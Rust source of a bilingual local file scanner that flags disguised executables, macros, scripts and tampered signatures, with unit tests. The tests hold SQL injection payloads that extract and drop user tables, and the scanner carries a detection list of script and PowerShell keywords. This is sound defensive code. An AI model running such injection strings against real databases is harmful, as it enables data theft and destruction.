//! « Vérificateur de fichiers » : analyse locale du contenu d'un fichier téléchargé ou récupéré sur une clé, avant de
//! l'ouvrir. Vrai type du fichier, double extension, programmes déguisés, macros Office, PDF piégés, scripts obfusqués,
//! archives piégées, instructions SQL cachées, web shells, signature numérique et marque « téléchargé depuis Internet ».
//!
//! Tout se passe sur la machine : aucune donnée n'est envoyée (sauf si vous cochez la vérification de réputation : seule l'empreinte
//! SHA-256 part alors, jamais le fichier), le fichier n'est **jamais exécuté**. Ce n'est pas un antivirus : il n'a aucune base de
//! signatures. Il donne une note de risque et ne dit donc jamais « sûr ».

mod archive;
mod binary;
mod content;
mod folder;
mod kinds;
mod model;
mod reputation;
mod rules;

use std::fs::File;
use std::io::Read;
use std::path::Path;

use crate::util::hex;
use multitool_core::i18n::tr;
use multitool_core::tf;
use md5::Md5;
use multitool_core::{format_size, Field, Grid, Input, Output, ProgressUpdate, Utility, UtilityError, UtilityInfo};
use sha1::Sha1;
use serde_json::json;
use sha2::{Digest, Sha256};

use model::{entropy, Class, Detected, Finding, Format, Level};

pub fn register(registry: &mut multitool_core::Registry) {
    registry.register(Box::new(FileScanner));
}

pub struct FileScanner;

/// Au-delà, seuls les 64 premiers Mo sont analysés (les empreintes couvrent tout le fichier).
const ANALYZE_LIMIT: u64 = 64 * 1024 * 1024;

/// Fragments de la chaîne de test EICAR (reconnue par tous les antivirus, inoffensive). Découpée pour que ce code
/// source ne soit pas lui-même pris pour un fichier de test par un antivirus.
const EICAR_A: &str = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$";
const EICAR_B: &str = "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

impl Utility for FileScanner {
    fn info(&self) -> UtilityInfo {
        UtilityInfo::new(
            "file_scanner",
            tr("Vérificateur de fichiers", "File checker"),
            tr("Analyse un fichier téléchargé ou venu d'une clé avant de l'ouvrir : vrai type, double extension, macros, scripts piégés, injections SQL, archives, signature. Rien n'est exécuté ni envoyé (sauf l'empreinte, si vous demandez la réputation).", "Analyses a file downloaded or coming from a USB stick before you open it: real type, double extension, macros, booby-trapped scripts, SQL injections, archives, signature. Nothing is run or sent (except the fingerprint, if you ask for the reputation)."),
            tr("Sécurité", "Security"),
        ).order(20)
    }

    fn fields(&self) -> Vec<Field> {
        vec![
            Field::file("path", tr("Fichier à analyser", "File to analyse")).optional(),
            Field::folder("folder", tr("…ou un dossier entier à parcourir (remplissez l'un ou l'autre)", "…or a whole folder to scan (fill in one or the other)")).default_value(json!("")).optional(),
            Field::checkbox("recursive", tr("Dossier : parcourir aussi les sous-dossiers", "Folder: also scan the subfolders")).default_value(json!(true)),
            Field::number("max_files", tr("Dossier : nombre maximal de fichiers analysés", "Folder: maximum number of files analysed"))
                .range(1.0, folder::MAX_FILES as f64)
                .default_value(json!(folder::DEFAULT_FILES)),
            Field::textarea("rules", tr("Règles personnalisées, au format YARA simplifié (facultatif)", "Custom rules, in simplified YARA format (optional)"))
                .placeholder(tr("rule Outil_interdit {\n  strings:\n    $a = \"PsExec\" nocase\n  condition:\n    $a\n}", "rule Forbidden_tool {\n  strings:\n    $a = \"PsExec\" nocase\n  condition:\n    $a\n}"))
                .optional().advanced(),
            Field::textarea("known_hashes", tr("Empreintes connues à signaler : SHA-256, SHA-1 ou MD5, une par ligne, nom facultatif ensuite (facultatif)", "Known fingerprints to flag: SHA-256, SHA-1 or MD5, one per line, optional name after it (optional)"))
                .optional().advanced(),
            Field::checkbox("reputation", tr("Un seul fichier : demander à CIRCL hashlookup si son empreinte est connue (envoie l'empreinte SHA-256, jamais le fichier)", "Single file: ask CIRCL hashlookup whether its fingerprint is known (sends the SHA-256 fingerprint, never the file)"))
                .default_value(json!(false)),
        ]
    }

    fn run(&self, input: &Input) -> Result<Output, UtilityError> {
        self.run_with_progress(input, &|_| {})
    }

    fn run_with_progress(&self, input: &Input, progress: &dyn Fn(ProgressUpdate)) -> Result<Output, UtilityError> {
        let file = input.string("path");
        let file = file.trim().trim_matches('"');
        let folder = input.string("folder");
        let folder = folder.trim().trim_matches('"');
        if file.is_empty() && folder.is_empty() {
            return Err(UtilityError::InvalidInput(tr("Choisissez le fichier ou le dossier à analyser.", "Choose the file or the folder to analyse.").into()));
        }
        if !file.is_empty() && !folder.is_empty() {
            return Err(UtilityError::InvalidInput(tr("Remplissez un seul des deux champs : un fichier ou un dossier.", "Fill in only one of the two fields: a file or a folder.").into()));
        }
        let custom = Custom::from_input(input)?;
        let ask_reputation = input.bool("reputation");
        if !folder.is_empty() {
            if ask_reputation {
                return Err(UtilityError::InvalidInput(tr("La réputation s'interroge pour un seul fichier (on n'envoie pas toutes les empreintes d'un dossier à un service public) : décochez la case ou choisissez un fichier.", "The reputation can only be queried for a single file (the fingerprints of a whole folder are not sent to a public service): untick the box or choose a file.").into()));
            }
            let options = folder::Options {
                recursive: input.bool("recursive"),
                max_files: (input.number("max_files").unwrap_or(folder::DEFAULT_FILES as f64).round() as usize).clamp(1, folder::MAX_FILES),
            };
            return folder::run(Path::new(folder), &options, &custom, progress);
        }
        let text = file;
        let path = Path::new(text);
        let meta = std::fs::metadata(path).map_err(|_| UtilityError::InvalidInput(tr("Fichier introuvable : vérifiez le chemin.", "File not found: check the path.").into()))?;
        if !meta.is_file() {
            return Err(UtilityError::InvalidInput(tr("Ce chemin est un dossier : utilisez le champ « dossier entier ».", "This path is a folder: use the “whole folder” field.").into()));
        }
        let size = meta.len();
        let name = path.file_name().map_or_else(|| text.to_string(), |n| n.to_string_lossy().into_owned());

        progress(ProgressUpdate::indeterminate(tr("Lecture du fichier et calcul des empreintes…", "Reading the file and computing the fingerprints…")));
        let inspected = inspect(path, size, ANALYZE_LIMIT, u64::MAX, progress)?;
        let hashes = inspected.hashes.clone().ok_or_else(|| UtilityError::Failed(tr("Calcul des empreintes impossible.", "Cannot compute the fingerprints.").into()))?;
        let mut analysis = analyze(&name, &inspected.head, size);
        analysis.findings.extend(custom.findings(&inspected.head, size, Some(&hashes)));
        drop(inspected);

        if let Some(zone) = read_zone_identifier(path) {
            analysis.findings.extend(parse_zone(&zone));
        } else if cfg!(windows) {
            analysis.findings.push(Finding::info(tr("Origine", "Origin"), tr("Aucune marque « téléchargé depuis Internet » : fichier créé sur cet ordinateur, copié depuis une clé ou un partage, ou marque retirée.", "No “downloaded from the Internet” mark: file created on this computer, copied from a USB stick or a share, or mark removed.")));
        }
        progress(ProgressUpdate::indeterminate(tr("Vérification de la signature…", "Checking the signature…")));
        if analysis.detected.class == Class::Executable || matches!(kinds::extension(&name).as_str(), "msi" | "dll" | "exe" | "ps1" | "sys" | "cab") {
            if let Some(out) = authenticode(path) {
                analysis.findings.extend(parse_signature(&out));
            }
        }
        let mut extra = custom.summary(&analysis.findings);
        if ask_reputation {
            progress(ProgressUpdate::indeterminate(tr("Interrogation de CIRCL hashlookup…", "Querying CIRCL hashlookup…")));
            let reputation = reputation::lookup(&reputation::service(), &hashes.sha256);
            analysis.findings.push(reputation::finding(&reputation));
            extra.push((tr("Réputation (CIRCL hashlookup)", "Reputation (CIRCL hashlookup)"), reputation::summary(&reputation)));
        }
        analysis.findings.sort_by_key(|f| f.level);
        Ok(report(&name, size, &analysis, &hashes, extra))
    }
}

/// Règles et empreintes fournies par la personne qui lance l'analyse (toutes deux facultatives).
#[derive(Debug, Default)]
pub struct Custom {
    rules: rules::RuleSet,
    known: rules::KnownHashes,
}

impl Custom {
    fn from_input(input: &Input) -> Result<Self, UtilityError> {
        let rules = rules::parse_rules(&input.string("rules")).map_err(|e| UtilityError::InvalidInput(tf!("Règles personnalisées : {e}.", "Custom rules: {e}.")))?;
        let known = rules::parse_known_hashes(&input.string("known_hashes")).map_err(|e| UtilityError::InvalidInput(format!("{e}.")))?;
        Ok(Custom { rules, known })
    }

    /// Constats des règles (sur le contenu lu) et des empreintes connues.
    fn findings(&self, head: &[u8], size: u64, hashes: Option<&Hashes>) -> Vec<Finding> {
        let mut findings = self.rules.evaluate(head, size);
        if let Some(hashes) = hashes {
            findings.extend(self.known.check(hashes));
        }
        findings
    }

    /// Lignes du résumé d'un fichier : combien de règles et d'empreintes, et ce qui a été déclenché.
    fn summary(&self, findings: &[Finding]) -> Vec<(&'static str, String)> {
        let mut rows = Vec::new();
        if !self.rules.is_empty() {
            let fired = findings.iter().filter(|f| f.title.starts_with("Règle personnalisée") || f.title.starts_with("Custom rule")).count();
            rows.push((tr("Règles personnalisées", "Custom rules"), tf!("{} règle(s), {fired} déclenchée(s)", "{} rule(s), {fired} triggered", self.rules.len())));
        }
        if !self.known.is_empty() {
            let hit = findings.iter().any(|f| f.title.starts_with("Empreinte connue") || f.title.starts_with("Known fingerprint"));
            rows.push((tr("Empreintes connues", "Known fingerprints"), tf!("{} dans la liste, {}", "{} in the list, {}", self.known.len(), if hit { tr("ce fichier y figure", "this file is in it") } else { tr("ce fichier n'y figure pas", "this file is not in it") })));
        }
        rows
    }
}

/// Contenu lu d'un fichier : début (pour l'analyse) et empreintes (`None` si le fichier dépasse la limite de calcul).
pub struct Inspected {
    pub head: Vec<u8>,
    pub hashes: Option<Hashes>,
}

/// Lit le fichier en une seule passe : garde les `head_limit` premiers octets et calcule les empreintes de tout le fichier,
/// sauf s'il dépasse `hash_limit` (on ne lit alors que le début).
fn inspect(path: &Path, size: u64, head_limit: u64, hash_limit: u64, progress: &dyn Fn(ProgressUpdate)) -> Result<Inspected, UtilityError> {
    let mut file = File::open(path).map_err(|e| UtilityError::Failed(tf!("Impossible d'ouvrir le fichier : {e}", "Cannot open the file: {e}")))?;
    let hashing = size <= hash_limit;
    let (mut s256, mut s1, mut m5) = (Sha256::new(), Sha1::new(), Md5::new());
    let mut head = Vec::with_capacity(size.min(head_limit) as usize);
    let mut buf = vec![0u8; 1024 * 1024];
    let (mut done, mut last) = (0u64, 0u64);
    loop {
        if !hashing && done >= head_limit {
            break;
        }
        let n = file.read(&mut buf).map_err(|e| UtilityError::Failed(tf!("Lecture interrompue : {e}", "Read interrupted: {e}")))?;
        if n == 0 {
            break;
        }
        if hashing {
            s256.update(&buf[..n]);
            s1.update(&buf[..n]);
            m5.update(&buf[..n]);
        }
        let room = head_limit.saturating_sub(head.len() as u64) as usize;
        head.extend_from_slice(&buf[..n.min(room)]);
        done += n as u64;
        if size > 0 && done - last > 16 * 1024 * 1024 {
            last = done;
            progress(ProgressUpdate::new(done as f64 / size as f64, tf!("{} lus sur {}", "{} read out of {}", format_size(done), format_size(size))));
        }
    }
    let hashes = hashing.then(|| Hashes { sha256: hex(&s256.finalize()), sha1: hex(&s1.finalize()), md5: hex(&m5.finalize()) });
    Ok(Inspected { head, hashes })
}

#[derive(Debug, Clone)]
pub struct Analysis {
    pub detected: Detected,
    pub findings: Vec<Finding>,
    pub entropy: f64,
}

/// Analyse en mémoire (premiers octets ou fichier entier). Pure : aucune écriture, aucune exécution.
pub fn analyze(name: &str, bytes: &[u8], size: u64) -> Analysis {
    let ext = kinds::extension(name);
    let detected = kinds::detect(bytes, &ext);
    let mut findings = kinds::name_findings(name, &detected);
    let truncated = size > bytes.len() as u64;
    if size == 0 {
        findings.push(Finding::new(Level::Low, tr("Fichier vide", "Empty file"), tr("Le fichier ne contient aucun octet : téléchargement interrompu, ou fichier sans intérêt.", "The file contains no bytes: interrupted download, or a file of no interest."), tr("Retéléchargez-le.", "Download it again.")));
    }
    if is_eicar(bytes) {
        findings.push(Finding::new(Level::Critical, tr("Fichier de test antivirus (EICAR)", "Antivirus test file (EICAR)"), tr("Ce fichier est la chaîne de test standard EICAR : elle est inoffensive, mais tous les antivirus la signalent comme un virus. C'est ce qu'utilisent les administrateurs pour vérifier leurs protections.", "This file is the standard EICAR test string: it is harmless, but every antivirus flags it as a virus. It is what administrators use to check their protections."), tr("Supprimez-le sauf si vous testez un antivirus.", "Delete it unless you are testing an antivirus.")));
    }
    match detected.format {
        Format::Pe => findings.extend(binary::analyze_pe(bytes)),
        Format::Elf => findings.extend(binary::analyze_elf(bytes)),
        Format::Zip => findings.extend(archive::analyze_zip(bytes, &ext)),
        Format::Ole => findings.extend(content::analyze_ole(bytes, &ext)),
        Format::Pdf => findings.extend(content::analyze_pdf(bytes)),
        Format::Rtf => findings.extend(content::analyze_rtf(bytes)),
        Format::Lnk => findings.extend(content::analyze_lnk(bytes)),
        Format::Rar | Format::SevenZip | Format::Gzip | Format::Iso => findings.push(archive::opaque_archive(detected.label)),
        Format::Script | Format::Html | Format::Text => findings.extend(content::analyze_text(bytes, &ext, detected.class, detected.format)),
        Format::Unknown if detected.class == Class::Unknown => findings.extend(content::analyze_text(bytes, &ext, Class::Text, Format::Text)),
        _ => {}
    }
    if matches!(detected.class, Class::Image | Class::Media | Class::Database) {
        // Une image ou un média peut cacher du texte actif : on ne regarde que le texte, pas la structure.
        if let Some(extra) = trailing_payload(bytes, detected.format) {
            findings.push(extra);
        }
    }
    if truncated {
        findings.push(Finding::info(partial_title(), tf!("Seuls les {} premiers Mo ont été analysés (le fichier en fait {}). {}", "Only the first {} MB were analysed (the file is {}). {}", bytes.len() / 1024 / 1024, format_size(size), hashes_cover_sentence())));
    }
    findings.sort_by_key(|f| f.level);
    Analysis { detected, findings, entropy: entropy(&bytes[..bytes.len().min(4 * 1024 * 1024)]) }
}

/// Titre du constat « Analyse partielle » : le mode dossier le reconnaît pour corriger sa phrase sur les empreintes.
pub(super) fn partial_title() -> &'static str {
    tr("Analyse partielle", "Partial analysis")
}

/// Fin de la phrase de l'analyse partielle quand les empreintes ont été calculées sur tout le fichier.
pub(super) fn hashes_cover_sentence() -> &'static str {
    tr("Les empreintes couvrent tout le fichier.", "The fingerprints cover the whole file.")
}

/// Vrai si le contenu est la chaîne de test EICAR (reconstituée en mémoire, jamais écrite dans un fichier du dépôt).
fn is_eicar(bytes: &[u8]) -> bool {
    if bytes.len() > 4096 {
        return false;
    }
    let needle = format!("{EICAR_A}{EICAR_B}");
    bytes.windows(needle.len()).any(|w| w == needle.as_bytes())
}

/// Un exécutable ou un script collé après la fin d'une image : fichier « polyglotte ».
fn trailing_payload(bytes: &[u8], format: Format) -> Option<Finding> {
    let end: Option<usize> = match format {
        Format::Png => bytes.windows(8).rposition(|w| w == b"IEND\xAE\x42\x60\x82").map(|p| p + 8),
        Format::Jpeg => bytes.windows(2).rposition(|w| w == [0xFF, 0xD9]).map(|p| p + 2),
        Format::Gif => bytes.iter().rposition(|&b| b == 0x3B).map(|p| p + 1),
        _ => None,
    };
    let end = end?;
    let tail = bytes.get(end..)?;
    if tail.len() < 64 {
        return None;
    }
    let mz = tail.windows(2).take(tail.len()).any(|w| w == b"MZ") && tail.windows(4).any(|w| w == b"PE\0\0");
    let script = String::from_utf8_lossy(tail).to_lowercase();
    let scripty = ["<?php", "<script", "powershell", "wscript.shell", "eval("].iter().any(|s| script.contains(s));
    if mz || scripty {
        Some(Finding::new(Level::Critical, tr("Programme ou script caché derrière l'image", "Program or script hidden behind the image"), tf!("{} octets suivent la fin réelle de l'image et contiennent {}. Cette technique sert à faire passer du code pour une image.", "{} bytes follow the real end of the image and contain {}. This technique is used to pass code off as an image.", tail.len(), if mz { tr("un programme Windows", "a Windows program") } else { tr("du code", "code") }), tr("N'ouvrez pas ce fichier ailleurs que dans un visionneur d'images ; supprimez-le.", "Do not open this file anywhere other than an image viewer; delete it.")))
    } else {
        None
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Hashes {
    pub sha256: String,
    pub sha1: String,
    pub md5: String,
}

/// Contenu du flux NTFS `Zone.Identifier` (Windows seulement) : où le fichier a été téléchargé.
fn read_zone_identifier(path: &Path) -> Option<String> {
    if !cfg!(windows) {
        return None;
    }
    let mut stream = path.as_os_str().to_os_string();
    stream.push(":Zone.Identifier");
    std::fs::read_to_string(std::path::PathBuf::from(stream)).ok()
}

/// Lit le flux `Zone.Identifier` de Windows (origine du téléchargement : zone, site d'où il vient, page de référence) et en tire des constats.
pub fn parse_zone(text: &str) -> Vec<Finding> {
    let mut zone = None;
    let mut host = None;
    let mut referrer = None;
    for line in text.lines() {
        let line = line.trim();
        if let Some(v) = line.strip_prefix("ZoneId=") {
            zone = v.trim().parse::<u32>().ok();
        } else if let Some(v) = line.strip_prefix("HostUrl=") {
            host = Some(v.trim().to_string());
        } else if let Some(v) = line.strip_prefix("ReferrerUrl=") {
            referrer = Some(v.trim().to_string());
        }
    }
    let mut out = Vec::new();
    let origin = match zone {
        Some(3) => tr("Internet", "Internet"),
        Some(4) => tr("site non fiable", "untrusted site"),
        Some(2) => tr("site de confiance", "trusted site"),
        Some(1) => tr("réseau local", "local network"),
        Some(0) => tr("cet ordinateur", "this computer"),
        _ => tr("origine inconnue", "unknown origin"),
    };
    let mut detail = tf!("Windows a marqué ce fichier comme venant de : {origin}.", "Windows marked this file as coming from: {origin}.");
    if let Some(h) = &host {
        detail.push_str(&tf!(" Adresse de téléchargement : {}.", " Download address: {}.", model::snippet(h)));
    }
    if let Some(r) = &referrer {
        detail.push_str(&tf!(" Page d'origine : {}.", " Referring page: {}.", model::snippet(r)));
    }
    out.push(Finding::info(tr("Origine du fichier", "File origin"), detail));
    if zone == Some(4) {
        out.push(Finding::new(Level::Medium, tr("Origine marquée non fiable", "Origin marked as untrusted"), tr("Le fichier vient d'une zone que Windows considère comme dangereuse.", "The file comes from a zone that Windows considers dangerous."), tr("Ne l'ouvrez que si vous connaissez la source.", "Open it only if you know the source.")));
    }
    out
}

/// Vérification Authenticode (Windows seulement), par PowerShell ; le chemin passe par une variable d'environnement
/// pour ne jamais être interprété comme du code.
fn authenticode(path: &Path) -> Option<String> {
    if !cfg!(windows) {
        return None;
    }
    let script = "$s = Get-AuthenticodeSignature -LiteralPath $env:MT_SCAN_PATH; \
                  $sub = ''; $iss = ''; if ($s.SignerCertificate) { $sub = $s.SignerCertificate.Subject; $iss = $s.SignerCertificate.Issuer }; \
                  \"$($s.Status)|$sub|$iss\"";
    let output = multitool_core::hidden_command("powershell")
        .args(["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", script])
        .env("MT_SCAN_PATH", path)
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    Some(String::from_utf8_lossy(&output.stdout).trim().to_string())
}

/// Traduit la sortie `Statut|Sujet|Émetteur` de la vérification de signature.
pub fn parse_signature(text: &str) -> Vec<Finding> {
    let line = text.lines().find(|l| l.contains('|')).unwrap_or("");
    let mut parts = line.splitn(3, '|');
    let status = parts.next().unwrap_or("").trim();
    let subject = parts.next().unwrap_or("").trim();
    let issuer = parts.next().unwrap_or("").trim();
    let who = if subject.is_empty() { String::new() } else { tf!(" Signataire : {}. Émetteur du certificat : {}.", " Signer: {}. Certificate issuer: {}.", model::snippet(subject), model::snippet(issuer)) };
    match status {
        "Valid" => vec![Finding::info(tr("Signature numérique valide", "Valid digital signature"), tf!("La signature est valide et le fichier n'a pas été modifié depuis.{who} Vérifiez que le nom du signataire est bien celui de l'éditeur attendu.", "The signature is valid and the file has not been modified since.{who} Check that the signer's name is the one of the publisher you expect."))],
        "NotSigned" => vec![Finding::new(Level::Low, tr("Fichier non signé", "Unsigned file"), tr("Aucune signature numérique : l'éditeur ne peut pas être vérifié.", "No digital signature: the publisher cannot be verified."), tr("Téléchargez-le seulement depuis le site officiel de l'éditeur.", "Download it only from the publisher's official site."))],
        "HashMismatch" => vec![Finding::new(Level::Critical, tr("Signature invalide : fichier modifié", "Invalid signature: file modified"), tf!("Le fichier a été modifié après sa signature : il a été altéré ou infecté.{who}", "The file was modified after it was signed: it has been tampered with or infected.{who}"), tr("Ne l'exécutez pas ; retéléchargez-le depuis la source officielle.", "Do not run it; download it again from the official source."))],
        "NotTrusted" | "UnknownError" | "Incompatible" | "NotSupportedFileFormat" => {
            let low = status == "NotSupportedFileFormat";
            vec![Finding::new(if low { Level::Info } else { Level::Medium }, tr("Signature non reconnue", "Signature not recognised"), tf!("Statut de la signature : {status}.{who}", "Signature status: {status}.{who}"), tr("Ne vous fiez pas à cet éditeur sans autre vérification.", "Do not trust this publisher without further checks."))]
        }
        "" => Vec::new(),
        other => vec![Finding::new(Level::Medium, tr("Signature à vérifier", "Signature to check"), tf!("Statut de la signature : {other}.{who}", "Signature status: {other}.{who}"), tr("Vérifiez l'éditeur manuellement (clic droit > Propriétés > Signatures numériques).", "Check the publisher manually (right-click > Properties > Digital Signatures)."))],
    }
}

/// Verdict d'un fichier, du plus grave au plus rassurant (jamais « sûr »).
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Verdict {
    VerySuspicious,
    Suspicious,
    Check,
    Clean,
}

impl Verdict {
    /// Libellé court, pour un tableau.
    pub fn label(self) -> &'static str {
        match self {
            Verdict::VerySuspicious => tr("Très suspect", "Very suspicious"),
            Verdict::Suspicious => tr("Suspect", "Suspicious"),
            Verdict::Check => tr("À vérifier", "To check"),
            Verdict::Clean => tr("Aucun signe inquiétant", "No sign of concern"),
        }
    }
}

/// Note de risque (somme des poids) et verdict : un constat critique suffit à tout rendre très suspect.
pub fn classify(findings: &[Finding]) -> (u32, Verdict) {
    let score: u32 = findings.iter().map(|f| f.level.weight()).sum();
    let worst = findings.iter().map(|f| f.level).min();
    let verdict = if worst == Some(Level::Critical) {
        Verdict::VerySuspicious
    } else if score >= 20 {
        Verdict::Suspicious
    } else if score >= 6 {
        Verdict::Check
    } else {
        Verdict::Clean
    };
    (score, verdict)
}

/// Note de risque : somme des poids, jamais « sûr ».
pub fn risk(findings: &[Finding]) -> (u32, &'static str) {
    let (score, verdict) = classify(findings);
    let text = match verdict {
        Verdict::VerySuspicious => tr("TRÈS SUSPECT : ne l'ouvrez pas et ne le lancez pas", "VERY SUSPICIOUS: do not open it and do not run it"),
        Verdict::Suspicious => tr("SUSPECT : plusieurs signes inquiétants, ne l'ouvrez pas sans être sûr de sa source", "SUSPICIOUS: several worrying signs, do not open it unless you are sure of its source"),
        Verdict::Check => tr("À VÉRIFIER : quelques points d'attention, contrôlez la source avant de l'ouvrir", "TO CHECK: a few points of attention, check the source before opening it"),
        Verdict::Clean => tr("Aucun signe inquiétant détecté dans le contenu", "No sign of concern found in the content"),
    };
    (score, text)
}

/// Présente le rapport d'analyse : verdict et score de risque, taille, entropie, empreintes, constats détaillés et rappel des limites d'une analyse statique.
fn report(name: &str, size: u64, a: &Analysis, h: &Hashes, extra: Vec<(&'static str, String)>) -> Output {
    let (score, verdict) = risk(&a.findings);
    let problems = a.findings.iter().filter(|f| f.level != Level::Info).count();
    let mut rows = vec![
        (tr("Fichier", "File"), name.to_string()),
        (tr("Verdict", "Verdict"), verdict.to_string()),
        (tr("Note de risque", "Risk score"), tf!("{score} ({problems} point(s) à examiner)", "{score} ({problems} point(s) to examine)")),
        (tr("Type réel", "Real type"), a.detected.label.to_string()),
        (tr("Taille", "Size"), tf!("{} ({size} octets)", "{} ({size} bytes)", format_size(size))),
        (tr("Entropie", "Entropy"), format!("{:.2} / 8 {}", a.entropy, if a.entropy > 7.2 { tr("(contenu chiffré ou compressé)", "(encrypted or compressed content)") } else { "" }).trim().to_string()),
        ("SHA-256", h.sha256.clone()),
        ("SHA-1", h.sha1.clone()),
        ("MD5", h.md5.clone()),
    ];
    rows.extend(extra);
    let mut grid = Grid::new(&[tr("Gravité", "Severity"), tr("Contrôle", "Check"), tr("Constat", "Finding"), tr("Que faire", "What to do")]);
    for f in &a.findings {
        grid.push(vec![f.level.label().to_string(), f.title.clone(), f.detail.clone(), f.advice.clone()]);
    }
    let note = tr("Cette analyse est locale et statique : elle lit le contenu sans jamais l'exécuter et n'a pas de base de signatures d'antivirus. \
Elle ne peut donc pas prouver qu'un fichier est sain. En cas de doute, cherchez l'empreinte SHA-256 ci-dessus sur virustotal.com (seule l'empreinte est envoyée, pas le fichier) et gardez votre antivirus à jour.", "This analysis is local and static: it reads the content without ever running it and has no antivirus signature database. It therefore cannot prove that a file is healthy. If in doubt, look up the SHA-256 fingerprint above on virustotal.com (only the fingerprint is sent, not the file) and keep your antivirus up to date.");
    Output::table(rows).with_grid(grid).with_text(note)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn eicar() -> Vec<u8> {
        format!("{EICAR_A}{EICAR_B}").into_bytes()
    }

    fn has(a: &Analysis, start: &str) -> Option<Level> {
        a.findings.iter().find(|f| f.title.starts_with(start)).map(|f| f.level)
    }

    fn titles(a: &Analysis) -> Vec<String> {
        a.findings.iter().map(|f| f.title.clone()).collect()
    }

    fn run_on(a: &Analysis) -> (u32, &'static str) {
        risk(&a.findings)
    }

    #[test]
    fn eicar_is_detected_and_described_as_harmless() {
        let bytes = eicar();
        let a = analyze("test.com", &bytes, bytes.len() as u64);
        let f = a.findings.iter().find(|f| f.title.starts_with("Fichier de test antivirus")).expect("eicar");
        assert_eq!(f.level, Level::Critical);
        assert!(f.detail.contains("inoffensive"));
        assert!(run_on(&a).1.starts_with("TRÈS SUSPECT"));
    }

    #[test]
    fn a_disguised_executable_is_critical() {
        let pe = binary::testing::build_pe(vec![binary::testing::Section { name: ".text", data: vec![1; 1024], virtual_size: 0, flags: binary::testing::CODE }], 0x1000, &["ExitProcess"]);
        let a = analyze("facture.pdf.exe", &pe, pe.len() as u64);
        assert_eq!(has(&a, "Double extension"), Some(Level::Critical), "{:?}", titles(&a));
        let a = analyze("photo.jpg", &pe, pe.len() as u64);
        assert_eq!(has(&a, "Programme déguisé"), Some(Level::Critical), "{:?}", titles(&a));
        assert!(run_on(&a).1.starts_with("TRÈS SUSPECT"));
    }

    #[test]
    fn a_honest_text_note_is_not_alarming_but_never_called_safe() {
        let a = analyze("notes.txt", b"Liste de courses : pain, lait, oeufs.\n", 37);
        let (score, verdict) = run_on(&a);
        assert_eq!(score, 0, "{:?}", titles(&a));
        assert_eq!(verdict, "Aucun signe inquiétant détecté dans le contenu");
        assert!(!verdict.to_lowercase().contains("sûr") && !verdict.to_lowercase().contains("sain"));
    }

    #[test]
    fn the_user_scenario_sql_injection_text_is_flagged() {
        let payload = b"username=admin' OR '1'='1'--&password=x\nid=1 UNION SELECT login, pass FROM users\n'; DROP TABLE users;--\n";
        let a = analyze("requetes.txt", payload, payload.len() as u64);
        assert!(has(&a, "Injection SQL").is_some(), "{:?}", titles(&a));
        assert!(run_on(&a).0 >= 20, "{:?}", run_on(&a));
    }

    #[test]
    fn a_png_with_a_hidden_program_is_critical() {
        let mut png = vec![0x89, b'P', b'N', b'G', 0x0D, 0x0A, 0x1A, 0x0A];
        png.extend(vec![0u8; 40]);
        png.extend(b"IEND\xAE\x42\x60\x82");
        let pe = binary::testing::build_pe(vec![binary::testing::Section { name: ".text", data: vec![1; 512], virtual_size: 0, flags: binary::testing::CODE }], 0x1000, &[]);
        let clean = analyze("a.png", &png, png.len() as u64);
        assert!(clean.findings.iter().all(|f| f.level == Level::Info), "{:?}", titles(&clean));
        png.extend(pe);
        let a = analyze("a.png", &png, png.len() as u64);
        assert_eq!(has(&a, "Programme ou script caché derrière l'image"), Some(Level::Critical), "{:?}", titles(&a));
    }

    #[test]
    fn empty_and_truncated_inputs_are_reported() {
        let a = analyze("vide.bin", b"", 0);
        assert_eq!(has(&a, "Fichier vide"), Some(Level::Low));
        let a = analyze("gros.txt", b"abc", 500 * 1024 * 1024);
        assert!(has(&a, "Analyse partielle").is_some());
    }

    #[test]
    fn zone_identifier_is_explained() {
        let f = parse_zone("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://exemple.fr/page\r\nHostUrl=https://exemple.fr/setup.exe\r\n");
        assert_eq!(f.len(), 1);
        assert!(f[0].detail.contains("Internet") && f[0].detail.contains("setup.exe") && f[0].detail.contains("page"));
        assert_eq!(parse_zone("ZoneId=4").len(), 2);
    }

    #[test]
    fn signature_statuses_are_translated() {
        let ok = parse_signature("Valid|CN=Mozilla Corporation, O=Mozilla Corporation|CN=DigiCert Trusted G4");
        assert_eq!(ok[0].level, Level::Info);
        assert!(ok[0].detail.contains("Mozilla"));
        assert_eq!(parse_signature("HashMismatch|CN=X|CN=Y")[0].level, Level::Critical);
        assert_eq!(parse_signature("NotSigned||")[0].level, Level::Low);
        assert_eq!(parse_signature("NotTrusted|CN=X|CN=X")[0].level, Level::Medium);
        assert!(parse_signature("").is_empty());
    }

    #[test]
    fn verdict_thresholds() {
        let low = vec![Finding::new(Level::Low, "a", "b", "c"); 2];
        assert!(risk(&low).1.starts_with("À VÉRIFIER"));
        let med = vec![Finding::new(Level::Medium, "a", "b", "c"); 2];
        assert!(risk(&med).1.starts_with("SUSPECT"));
        assert!(risk(&[Finding::info("a", "b")]).1.starts_with("Aucun signe"));
    }

    #[test]
    fn the_reputation_is_asked_for_one_file_only_and_only_the_hash_is_sent() {
        use std::io::Read;
        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let base = format!("http://127.0.0.1:{}", listener.local_addr().unwrap().port());
        let server = std::thread::spawn(move || {
            let (mut stream, _) = listener.accept().unwrap();
            let mut buffer = [0u8; 4096];
            let n = stream.read(&mut buffer).unwrap();
            let body = r#"{"FileName":"abc.txt","FileSize":"3","hashlookup:trust":80,"source":"NSRL"}"#;
            let _ = write!(stream, "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}", body.len());
            String::from_utf8_lossy(&buffer[..n]).into_owned()
        });
        let dir = std::env::temp_dir().join(format!("mt-scan-rep-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("secret-interne.txt");
        std::fs::File::create(&file).unwrap().write_all(b"abc").unwrap();
        // Dossier + réputation : refusé avant tout envoi.
        let refused = FileScanner.run(&Input::new().with("folder", dir.to_string_lossy().to_string()).with("reputation", true)).unwrap_err().to_string();
